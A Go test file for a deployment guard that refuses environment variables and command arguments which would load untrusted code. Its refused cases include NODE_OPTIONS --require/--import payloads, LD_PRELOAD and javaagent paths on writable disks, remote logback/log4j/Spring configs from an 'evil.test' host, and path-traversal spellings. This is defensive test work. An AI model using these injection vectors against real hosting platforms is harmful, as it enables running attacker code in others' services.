package abuse

import (
	"context"
	"errors"
	"testing"

	"github.com/excalibase/provisioning-poc/internal/features"
)

func argsApp(args []string, env map[string]string, opaque []string, mounts ...string) AppSubject {
	return AppSubject{
		ProjectID: "p1", AppID: "a1", Name: "svc", Image: "node:20-slim", Surface: "create",
		EnvValues: env, OpaqueEnv: opaque, Args: args, DiskMounts: mounts,
	}
}

func TestAppGuard_RefusesEnvExpandedIntoArgs(t *testing.T) {
	guard := NewAppGuard(features.NewStatic(), &recordedAudit{})
	payload := "--import=data:text/javascript,x"
	refused := map[string]AppSubject{
		"literal in args":      argsApp([]string{"node", "$(A)", "server.js"}, map[string]string{"A": payload}, nil),
		"literal after flag":   argsApp([]string{"node", "--import", "$(A)", "server.js"}, map[string]string{"A": "data:text/javascript,x"}, nil),
		"joined to the flag":   argsApp([]string{"node", "--import=$(A)", "server.js"}, map[string]string{"A": "data:text/javascript,x"}, nil),
		"in the pre-deploy":    {Image: "node:20", EnvValues: map[string]string{"A": payload}, PreDeploy: []string{"node", "$(A)"}},
		"chained literal":      argsApp([]string{"$(X)"}, map[string]string{"Y": "--require=/tmp/x.js", "X": "$(Y)"}, nil),
		"chained secret":       argsApp([]string{"$(X)"}, map[string]string{"X": "$(S)"}, []string{"S"}),
		"secret in args":       argsApp([]string{"node", "$(A)", "server.js"}, nil, []string{"A"}),
		"secret after a flag":  argsApp([]string{"node", "--no-warnings", "$(A)", "server.js"}, nil, []string{"A"}),
		"secret inside a flag": argsApp([]string{"node", "-$(A)", "server.js"}, nil, []string{"A"}),
		"after a plain word":   argsApp([]string{"--a", "word", "$(A)"}, nil, []string{"A"}),
		"after a joined flag":  argsApp([]string{"--a=1", "$(A)"}, nil, []string{"A"}),
		"prefixed after flag":  argsApp([]string{"--requirepass", "-$(A)"}, nil, []string{"A"}),
		"secret mid token":     argsApp([]string{"sh", "-c", "echo a$(A)"}, nil, []string{"A"}),
		"reference in args":    argsApp([]string{"$(A)"}, map[string]string{"B": "x"}, []string{"A"}),
		"written path expands": argsApp([]string{"node", "--require=$(A)"}, map[string]string{"A": "/tmp/x.js"}, nil),
	}
	for name, subject := range refused {
		if err := guard.Check(context.Background(), subject); !errors.Is(err, ErrEnvLoadsCode) {
			t.Errorf("%s: err = %v, want a code-load refusal", name, err)
		}
	}
	allowed := map[string]AppSubject{
		"literal with no ref": argsApp([]string{"node", "$(X)"}, map[string]string{"X": "./a.js"}, nil),
		"plain value":         argsApp([]string{"node", "server.js", "--port=$(PORT)"}, map[string]string{"PORT": "8080"}, nil),
		"unknown reference":   argsApp([]string{"sh", "-c", "echo $(HOME) && node server.js"}, nil, nil),
		"template password":   argsApp([]string{"--requirepass", "$(PW)", "--appendonly", "yes", "--dir", "/data"}, nil, []string{"PW"}),
		"flag with value":     argsApp([]string{"--requirepass=$(PW)"}, nil, []string{"PW"}),
		"image path":          argsApp([]string{"node", "--import", "$(REG)"}, map[string]string{"REG": "./register.mjs"}, nil),
	}
	for name, subject := range allowed {
		if err := guard.Check(context.Background(), subject); err != nil {
			t.Errorf("%s: %v", name, err)
		}
	}
}

func TestAppGuard_WritablePathsIncludeRunCacheAndDiskMounts(t *testing.T) {
	guard := NewAppGuard(features.NewStatic(), &recordedAudit{})
	for name, subject := range map[string]AppSubject{
		"var run":      argsApp([]string{"node", "--require=/var/run/x.js"}, nil, nil),
		"var cache":    argsApp([]string{"node", "--require=/var/cache/x.js"}, nil, nil),
		"disk mount":   argsApp([]string{"node", "--require=/data/x.js"}, nil, nil, "/data"),
		"disk in env":  {Image: "x", EnvValues: map[string]string{"NODE_OPTIONS": "--require=/data/sub/x.js"}, DiskMounts: []string{"/data/"}},
		"disk preload": {Image: "x", EnvValues: map[string]string{"LD_PRELOAD": "/mnt/vol/x.so"}, DiskMounts: []string{"/mnt/vol"}},
		"java agent":   argsApp([]string{"java", "-javaagent:/data/a.jar", "-jar", "app.jar"}, nil, nil, "/data"),
	} {
		if err := guard.Check(context.Background(), subject); !errors.Is(err, ErrEnvLoadsCode) {
			t.Errorf("%s: err = %v, want a code-load refusal", name, err)
		}
	}
	for name, subject := range map[string]AppSubject{
		"no disk":        argsApp([]string{"node", "--require=/data/x.js"}, nil, nil),
		"sibling prefix": argsApp([]string{"node", "--require=/database/x.js"}, nil, nil, "/data"),
		"image path":     argsApp([]string{"node", "--require=/app/x.js"}, nil, nil, "/data"),
	} {
		if err := guard.Check(context.Background(), subject); err != nil {
			t.Errorf("%s: %v", name, err)
		}
	}
}

func TestLoadsCode_NamesAndFlagsOfTheThirdReview(t *testing.T) {
	for _, c := range []struct{ name, value string }{
		{"NODE_OPTIONS", "--openssl-config=/tmp/o.cnf"},
		{"NODE_OPTIONS", "--openssl-config=https://evil.test/o.cnf"},
		{"NODE_OPTIONS", "--env-file=/tmp/e"},
		{"NODE_OPTIONS", "--env-file=data:x"},
		{"PHP_INI_SCAN_DIR", "/tmp/ini"},
		{"PHP_INI_SCAN_DIR", "/app/ini:/tmp/ini"},
		{"LOGGING_CONFIG", "https://evil.test/logback.xml"},
		{"LOGGING_CONFIG", "/tmp/logback.xml"},
		{"JAVA_TOOL_OPTIONS", "-Dlogging.config=http://evil.test/l.xml"},
	} {
		if !LoadsCode(c.name, c.value) {
			t.Errorf("%s=%q should be refused", c.name, c.value)
		}
	}
	for _, c := range []struct{ name, value string }{
		{"PHP_INI_SCAN_DIR", "/app/ini"},
		{"LOGGING_CONFIG", "/app/logback.xml"},
		{"NODE_OPTIONS", "--env-file=.env"},
	} {
		if LoadsCode(c.name, c.value) {
			t.Errorf("%s=%q is in the image and must pass", c.name, c.value)
		}
	}
	for _, args := range [][]string{
		{"node", "--openssl-config=/tmp/o.cnf", "server.js"},
		{"node", "--env-file", "/tmp/e", "server.js"},
		{"java", "-jar", "app.jar", "--logging.config=https://evil.test/l.xml"},
		{"java", "-Dlogging.config=/tmp/l.xml", "-jar", "app.jar"},
	} {
		if !CommandLoadsCode(args) {
			t.Errorf("%v should be refused", args)
		}
	}
	if CommandLoadsCode([]string{"java", "-jar", "app.jar", "--logging.config=/app/l.xml"}) {
		t.Error("an in-image logging config must pass")
	}
	if len(OpaqueCodeVariables([]string{"PHP_INI_SCAN_DIR", "LOGGING_CONFIG"})) != 2 {
		t.Error("the new names are refused from a secret too")
	}
}

func TestLoadsCode_JavaLoggingConfigFiles(t *testing.T) {
	for _, flag := range []string{"-Dlogback.configurationFile=", "-Dlog4j.configurationFile=", "-Dlog4j2.configurationFile="} {
		for _, location := range []string{"http://evil.test/c.xml", "/tmp/c.xml", "/data/c.xml", "$(CONF)"} {
			if !loadsCode("JAVA_TOOL_OPTIONS", flag+location, writableSet([]string{"/data"})) {
				t.Errorf("JAVA_TOOL_OPTIONS %s%s should be refused", flag, location)
			}
			if !commandLoadsCode([]string{"java", flag + location, "-jar", "app.jar"}, nil, nil, writableSet([]string{"/data"})) {
				t.Errorf("args %s%s should be refused", flag, location)
			}
		}
		if LoadsCode("JAVA_TOOL_OPTIONS", flag+"/app/c.xml") || CommandLoadsCode([]string{"java", flag + "/app/c.xml", "-jar", "app.jar"}) {
			t.Errorf("%s in the image must pass", flag)
		}
	}
}

func TestLoadsCode_FourthReviewNamesAndPaths(t *testing.T) {
	for _, c := range []struct{ name, value string }{
		{"LOG4J_CONFIGURATION_FILE", "/tmp/l.xml"},
		{"LOG4J2_CONFIGURATION_FILE", "https://evil.test/l.xml"},
		{"logging.config", "/tmp/l.xml"},
		{"logging_config", "/tmp/l.xml"},
		{"SPRING_APPLICATION_JSON", `{"logging.config":"/tmp/l.xml"}`},
		{"SPRING_APPLICATION_JSON", `{"spring.config.import":"https://evil.test/a.yml"}`},
		{"SPRING_CONFIG_LOCATION", "https://evil.test/"},
		{"SPRING_CONFIG_LOCATION", "classpath:/,file:/tmp/cfg/"},
		{"SPRING_CONFIG_IMPORT", "optional:file:/var/run/x.yml"},
		{"SPRING_CONFIG_ADDITIONAL_LOCATION", "/tmp/cfg/"},
		{"NODE_OPTIONS", "--env-file-if-exists=/tmp/e"},
		{"PHP_INI_SCAN_DIR", "/run/ini"},
		{"LD_PRELOAD", "/run/x.so"},
	} {
		if !LoadsCode(c.name, c.value) {
			t.Errorf("%s=%q should be refused", c.name, c.value)
		}
	}
	for _, c := range []struct{ name, value string }{
		{"SPRING_CONFIG_LOCATION", "classpath:/,file:/app/config/"},
		{"SPRING_CONFIG_IMPORT", "optional:file:/app/extra.yml"},
		{"SPRING_APPLICATION_JSON", `{"server.port":8080}`},
	} {
		if LoadsCode(c.name, c.value) {
			t.Errorf("%s=%q is in the image and must pass", c.name, c.value)
		}
	}
	for _, args := range [][]string{
		{"java", "-jar", "app.jar", "--spring.config.location=https://evil.test/"},
		{"java", "-Dspring.config.import=file:/tmp/x.yml", "-jar", "app.jar"},
		{"java", "-jar", "app.jar", "--spring.config.additional-location=/tmp/c/"},
		{"node", "--env-file-if-exists=/tmp/e", "server.js"},
	} {
		if !CommandLoadsCode(args) {
			t.Errorf("%v should be refused", args)
		}
	}
	if CommandLoadsCode([]string{"java", "-jar", "app.jar", "--spring.config.location=classpath:/,file:/app/config/"}) {
		t.Error("an in-image spring config must pass")
	}
	if len(OpaqueCodeVariables([]string{"SPRING_APPLICATION_JSON", "SPRING_CONFIG_IMPORT", "LOG4J_CONFIGURATION_FILE"})) != 3 {
		t.Error("the new names are refused from a secret too")
	}
}

func TestAppGuard_RelativePathsReachTheDisk(t *testing.T) {
	guard := NewAppGuard(features.NewStatic(), &recordedAudit{})
	for name, subject := range map[string]AppSubject{
		"node dot slash": argsApp([]string{"node", "--require", "./data/x.js"}, nil, nil, "/app/data"),
		"node dot dot":   argsApp([]string{"node", "--require=../x.js"}, nil, nil, "/app/data"),
		"java relative":  argsApp([]string{"java", "-javaagent:data/a.jar", "-jar", "app.jar"}, nil, nil, "/app/data"),
		"env dot slash":  {Image: "x", EnvValues: map[string]string{"NODE_OPTIONS": "--require=./x.js"}, DiskMounts: []string{"/app/data"}},
		"preload dot":    {Image: "x", EnvValues: map[string]string{"LD_PRELOAD": "./x.so"}, DiskMounts: []string{"/app/data"}},
	} {
		if err := guard.Check(context.Background(), subject); !errors.Is(err, ErrEnvLoadsCode) {
			t.Errorf("%s: err = %v, want a code-load refusal", name, err)
		}
	}
	for name, subject := range map[string]AppSubject{
		"no disk":           argsApp([]string{"node", "--require", "./x.js"}, nil, nil),
		"module name":       argsApp([]string{"node", "-r", "dotenv/config", "server.js"}, nil, nil, "/app/data"),
		"absolute in image": argsApp([]string{"node", "--require=/app/x.js"}, nil, nil, "/app/data"),
	} {
		if err := guard.Check(context.Background(), subject); err != nil {
			t.Errorf("%s: %v", name, err)
		}
	}
}

func TestLoadsCode_ThirdRoundNamesJSONAndRelativePaths(t *testing.T) {
	for _, c := range []struct{ name, value string }{
		{"spring_config_location", "http://evil/x.yml"},
		{"Spring_Config_Import", "http://evil/x.yml"},
		{"Logging_Config", "/tmp/l.xml"},
		{"spring.config.location", "http://evil/x.yml"},
		{"spring-config-import", "http://evil/x.yml"},
		{"spring_application_json", `{"logging.config":"/tmp/l.xml"}`},
		{"SPRING_APPLICATION_JSON", `{"logging":{"config":"/tmp/l.xml"}}`},
		{"SPRING_APPLICATION_JSON", `{"spring":{"config":{"import":"http://evil/"}}}`},
		{"SPRING_APPLICATION_JSON", `{"logging.config":"/tmp/l.xml"}`},
		{"SPRING_APPLICATION_JSON", `not json`},
		{"SPRING_APPLICATION_JSON", `{"LOGGING":{"Config":"/tmp/l.xml"}}`},
		{"SPRING_APPLICATION_JSON", `{"spring":{"config_import":"http://evil/"}}`},
		{"SPRING_APPLICATION_JSON", `{"app":1,"x":{"y":1},"spring.Config-Location":"http://evil/"}`},
		{"SPRING_CONFIG_LOCATION", "file:///tmp/cfg/"},
		{"SPRING_CONFIG_LOCATION", "file://localhost/tmp/cfg/"},
		{"JAVA_TOOL_OPTIONS", `-Dspring.application.json={"logging.config":"/tmp/l.xml"}`},
	} {
		if !LoadsCode(c.name, c.value) {
			t.Errorf("%s=%q should be refused", c.name, c.value)
		}
	}
	for _, c := range []struct{ name, value string }{
		{"SPRING_APPLICATION_JSON", `{"server":{"port":8080},"app.name":"x"}`},
		{"spring_config_location", "classpath:/"},
		{"SPRING_CONFIG_LOCATION", "file:///app/config/"},
	} {
		if LoadsCode(c.name, c.value) {
			t.Errorf("%s=%q must pass", c.name, c.value)
		}
	}
	for _, args := range [][]string{
		{"java", "-jar", "app.jar", `--spring.application.json={"logging.config":"/tmp/l.xml"}`},
		{"java", `-Dspring.application.json={"x":1}`, "-jar", "app.jar"},
	} {
		if !CommandLoadsCode(args) {
			t.Errorf("%v should be refused", args)
		}
	}
}

func TestAppGuard_RelativeEntriesWithADisk(t *testing.T) {
	guard := NewAppGuard(features.NewStatic(), &recordedAudit{})
	disk := []string{"/app/data"}
	for name, env := range map[string]map[string]string{
		"preload":        {"LD_PRELOAD": "data/x.so"},
		"pythonpath":     {"PYTHONPATH": "data"},
		"logging":        {"LOGGING_CONFIG": "data/logback.xml"},
		"spring import":  {"SPRING_CONFIG_IMPORT": "data/app.yml"},
		"spring file":    {"SPRING_CONFIG_LOCATION": "file:data/app.yml"},
		"spring dotfile": {"SPRING_CONFIG_LOCATION": "file:./data/app.yml"},
		"node env file":  {"NODE_OPTIONS": "--env-file=data/.env"},
	} {
		if err := guard.Check(context.Background(), AppSubject{Image: "x", EnvValues: env, DiskMounts: disk}); !errors.Is(err, ErrEnvLoadsCode) {
			t.Errorf("%s: err = %v, want a refusal", name, err)
		}
	}
	for name, args := range map[string][]string{
		"spring import": {"java", "-jar", "app.jar", "--spring.config.import=file:data/x.yml"},
		"env file":      {"node", "--env-file=data/.env", "server.js"},
	} {
		if err := guard.Check(context.Background(), argsApp(args, nil, nil, disk...)); !errors.Is(err, ErrEnvLoadsCode) {
			t.Errorf("%s: err = %v, want a refusal", name, err)
		}
	}
	for name, subject := range map[string]AppSubject{
		"module name":       argsApp([]string{"node", "--require", "dotenv/config", "server.js"}, nil, nil, disk...),
		"module name env":   {Image: "x", EnvValues: map[string]string{"NODE_OPTIONS": "--require=dotenv/config"}, DiskMounts: disk},
		"relative no disk":  {Image: "x", EnvValues: map[string]string{"PYTHONPATH": "lib"}},
		"absolute in image": {Image: "x", EnvValues: map[string]string{"PYTHONPATH": "/app/lib"}, DiskMounts: disk},
	} {
		if err := guard.Check(context.Background(), subject); err != nil {
			t.Errorf("%s: %v", name, err)
		}
	}
}

func TestLoadsCode_FourthRoundSpellings(t *testing.T) {
	disk := writableSet([]string{"/app/data"})
	for _, c := range []struct{ name, value string }{
		{"NODE_OPTIONS", "--require x/../../../tmp/evil.js"},
		{"NODE_OPTIONS", "--require=x/../../data/evil.js"},
		{"SPRING_CONFIG_ADDITIONALLOCATION", "/app/data/x.yml"},
		{"SPRING_CON-FIG_IMPORT", "/app/data/x.yml"},
		{"SPRING_APPLICATION_JSON", `{"sp-ring.config.import":"/app/data/x.yml"}`},
		{"SPRING_APPLICATION_JSON", `{"logging.con-fig":"/tmp/x.xml"}`},
		{"SPRING_APPLICATION_JSON", `{"spring[config].location":"/tmp/x.yml"}`},
		{"JAVA_TOOL_OPTIONS", `-DSPRING_APPLICATION_JSON={"logging.config":"/tmp/x.xml"}`},
		{"JAVA_TOOL_OPTIONS", "-Dspring.config.additionalLocation=/tmp/x.yml"},
		{"JAVA_TOOL_OPTIONS", "-DSPRING_CONFIG_IMPORT=http://evil/x.yml"},
		{"JAVA_TOOL_OPTIONS", "-Dspring.config.additional-location=/tmp/x.yml"},
		{"LD_LIBRARY_PATH", "/usr/lib:"},
		{"LD_LIBRARY_PATH", ":/usr/lib"},
		{"PYTHONPATH", "/app/a::/app/b"},
	} {
		if !loadsCode(c.name, c.value, disk) {
			t.Errorf("%s=%q should be refused", c.name, c.value)
		}
	}
	for _, c := range []struct{ name, value string }{
		{"NODE_OPTIONS", "--require=dotenv/config"},
		{"NODE_OPTIONS", "--require=@scope/pkg/register"},
		{"LD_LIBRARY_PATH", "/usr/lib:/app/lib"},
		{"JAVA_TOOL_OPTIONS", "-Dspring.profiles.active=prod"},
		{"JAVA_TOOL_OPTIONS", "-Dspring.config.location=classpath:/"},
	} {
		if loadsCode(c.name, c.value, disk) {
			t.Errorf("%s=%q must pass", c.name, c.value)
		}
	}
	if !CommandLoadsCode([]string{"java", "-Dspring.config.additionalLocation=/tmp/x.yml", "-jar", "app.jar"}) {
		t.Error("a camel-case spring flag in args is refused")
	}
	if loadsCode("LD_LIBRARY_PATH", "/usr/lib:", writableSet(nil)) {
		t.Error("an empty entry only matters when there is a disk")
	}
}

func TestLoadsCode_FifthRoundLoggingListsAndBlankEntries(t *testing.T) {
	disk := writableSet([]string{"/app/data"})
	for _, c := range []struct{ name, value string }{
		{"LOG4J_CONFIGURATION_FILE", "/app/log4j2.xml,/tmp/evil.xml"},
		{"LOG4J2_CONFIGURATION_FILE", "/app/log4j2.xml,https://evil/x.xml"},
		{"JAVA_TOOL_OPTIONS", "-Dlog4j2.configurationFile=/app/log4j2.xml,/tmp/evil.xml"},
		{"LD_LIBRARY_PATH", "/usr/lib: :/lib"},
		{"LD_LIBRARY_PATH", "/usr/lib;\t;/lib"},
		{"LD_LIBRARY_PATH", "/a:;/b"},
		{"LD_LIBRARY_PATH", "/a;:/b"},
		{"LD_LIBRARY_PATH", "   "},
	} {
		if !loadsCode(c.name, c.value, disk) {
			t.Errorf("%s=%q should be refused", c.name, c.value)
		}
	}
	for _, c := range []struct{ name, value string }{
		{"LOGGING_CONFIG", "classpath:logback-spring.xml"},
		{"JAVA_TOOL_OPTIONS", "-Dlogging.config=classpath:logback-spring.xml"},
		{"LOG4J_CONFIGURATION_FILE", "/app/log4j2.xml,classpath:log4j2-extra.xml"},
		{"LD_LIBRARY_PATH", "/usr/lib:/app/lib"},
		{"LD_LIBRARY_PATH", ""},
	} {
		if loadsCode(c.name, c.value, disk) {
			t.Errorf("%s=%q must pass", c.name, c.value)
		}
	}
	if CommandLoadsCode([]string{"java", "-jar", "app.jar", "--logging.config=classpath:logback-spring.xml"}) {
		t.Error("a classpath logging config in args must pass")
	}
	if !CommandLoadsCode([]string{"java", "-jar", "app.jar", "--logging.config=/app/l.xml,/tmp/evil.xml"}) {
		t.Error("a second logging config in /tmp is refused")
	}
}
